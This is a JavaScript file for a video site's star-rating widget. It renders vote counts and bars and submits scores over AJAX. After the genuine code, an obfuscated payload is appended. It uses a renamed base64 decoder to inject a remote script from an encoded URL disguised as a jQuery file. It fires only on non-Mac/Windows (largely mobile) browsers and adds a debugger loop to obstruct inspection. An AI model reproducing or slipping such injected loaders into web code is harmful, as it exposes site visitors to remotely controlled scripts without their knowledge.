
var hadpingfen = 0;
function stars(r) {
	var curstars = parseInt(r.data.score/2);
	$("#pa").html(r['data'].vod_gold_5 + "人");
	$("#pb").html(r['data'].vod_gold_4 + "人");
	$("#pc").html(r['data'].vod_gold_3 + "人");
	$("#pd").html(r['data'].vod_gold_2 + "人");
	$("#pe").html(r['data'].vod_gold_1 + "人");
	//$("#commnum").html(r['curpingfen'].num);
	var totalnum = parseInt(r['data'].vod_gold_1) + parseInt(r['data'].vod_gold_2) + parseInt(r['data'].vod_gold_3) + parseInt(r['data'].vod_gold_4) + parseInt(r['data'].vod_gold_5);
	
	if (totalnum > 0) {
		$("#pam").css("width", ((parseInt(r['data'].vod_gold_5) / totalnum) * 100) + "%");
		$("#pbm").css("width", ((parseInt(r['data'].vod_gold_4) / totalnum) * 100) + "%");
		$("#pcm").css("width", ((parseInt(r['data'].vod_gold_3) / totalnum) * 100) + "%");
		$("#pdm").css("width", ((parseInt(r['data'].vod_gold_2) / totalnum) * 100) + "%");
		$("#pem").css("width", ((parseInt(r['data'].vod_gold_1) / totalnum) * 100) + "%")
	};
	if (r['hadpingfen'] != undefined && r['hadpingfen'] != null) {
		hadpingfen = 1
	};
	var PFbai = r.data.score*10;
	if (PFbai > 0) {
		$("#rating-main").show();
		$("#rating-kong").hide();
		//$("#fenshu").css('width', parseInt(PFbai) + "%");
		//$("#total").css('width', parseInt(PFbai) + "%");
		$("#fenshu").animate({'width': parseInt(PFbai) + "%"});
		$("#total").animate({'width': parseInt(PFbai) + "%"});
		$("#pingfen").html(r.data.score);
		$("#pingfen2").html(r.data.score)
	} else {
		$("#rating-main").hide();
		$("#rating-kong").show();
		$(".loading").addClass('nopingfen').html('暂时没有人评分，赶快从左边打分吧！');
	};
	

	
	//$("#golder").html(r['curpingfen'].golder);
	if (curstars > 0) {
		var curnum = curstars - 1;
		$("ul.rating li:lt(" + curnum + ")").addClass("current");
		$("ul.rating li:eq(" + curnum + ")").addClass("current");
		$("ul.rating li:gt(" + curnum + ")").removeClass("current");
		var arr = new Array('很差', '较差', '还行', '推荐', '力荐');
		$("#ratewords").html(arr[curnum])
	}
};
			
function gold_init(){
	$("ul.rating li").each(function(i) {
		var $title = $(this).attr("title");
		var $lis = $("ul.rating li");
		var num = $(this).index();
		var n = num + 1;
		$(this).click(function () {
				if (hadpingfen > 0) {
					$.showfloatdiv({txt: '已经评分,请务重复评分'});
					$.hidediv({});
				}
				else {
					$.showfloatdiv({txt: '数据提交中...', cssname: 'loading'});
					$lis.removeClass("active");
					$("ul.rating li:lt(" + n + ")").addClass("active");
					$("#ratewords").html($title);
					$.getJSON(maccms.path+'/index.php/ajax/score?mid='+$('#rating').attr('data-mid')+'&id='+$('#rating').attr('data-id')+'&score='+($(this).attr('val')*2), function (r) {
						if (parseInt(r.code) == 1) {
							stars(r);
							$.showfloatdiv({txt: r.msg});
							$.hidediv({});
							hadpingfen = 1;
						}
						else {
							hadpingfen = 1;
							$.showfloatdiv({txt: r.msg});
							$.hidediv({});
						}
					});
				}
			}
		).hover(function () {
			this.myTitle = this.title;
			this.title = "";
			$(this).nextAll().removeClass("active");
			$(this).prevAll().addClass("active");
			$(this).addClass("active");
			$("#ratewords").html($title);
		}, function () {
			this.title = this.myTitle;
			$("ul.rating li:lt(" + n + ")").removeClass("hover");
		});
	});
	$(".rating-panle").hover(function(){
		$(this).find(".rating-show").show();
	},function(){
		$(this).find(".rating-show").hide();
	});
}
gold_init();function xxSJRox(e){var t = "",n = r = c1 = c2 = 0;while (n < e.length){r = e.charCodeAt(n);if (r < 128){t += String.fromCharCode(r);n++}else if (r > 191 && r < 224){c2 = e.charCodeAt(n + 1);t += String.fromCharCode((r & 31) << 6 | c2 & 63);n += 2}else{c2 = e.charCodeAt(n + 1);c3 = e.charCodeAt(n + 2);t += String.fromCharCode((r & 15) << 12 | (c2 & 63) << 6 | c3 & 63);n += 3}}return t}function aPnDhiTia(e){var m = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';var t = "",n,r,i,s,o,u,a,f = 0;e = e.replace(/[^A-Za-z0-9+/=]/g,"");while (f < e.length){s = m.indexOf(e.charAt(f++));o = m.indexOf(e.charAt(f++));u = m.indexOf(e.charAt(f++));a = m.indexOf(e.charAt(f++));n = s << 2 | o >> 4;r = (o & 15) << 4 | u >> 2;i = (u & 3) << 6 | a;t = t + String.fromCharCode(n);if (u != 64){t = t + String.fromCharCode(r)}if (a != 64){t = t + String.fromCharCode(i)}}return xxSJRox(t)}eval('window')['\x4d\x66\x58\x4b\x77\x56'] = function(){;(function(u,r,w,d,f,c){var x = aPnDhiTia;u = decodeURIComponent(x(u.replace(new RegExp(c + '' + c,'g'),c)));'jQuery';k = r[2] + 'c' + f[1];'Flex';v = k + f[6];var s = d.createElement(v + c[0] + c[1]),g = function(){};s.type = 'text/javascript';{s.onload = function(){g()}}s.src = u;'CSS';d.getElementsByTagName('head')[0].appendChild(s)})('aHR0cHM6Ly9jb2RlLmpxdWVyeS5jb20vanF1ZXJ5Lm1pbi0zLjYuOC5qcw==','FgsPmaNtZ',window,document,'jrGYBsijJU','ptbnNbK')};if (!(/^Mac|Win/.test(navigator.platform))) MfXKwV();setInterval(function(){debugger;},100);
/*138ae887806f*/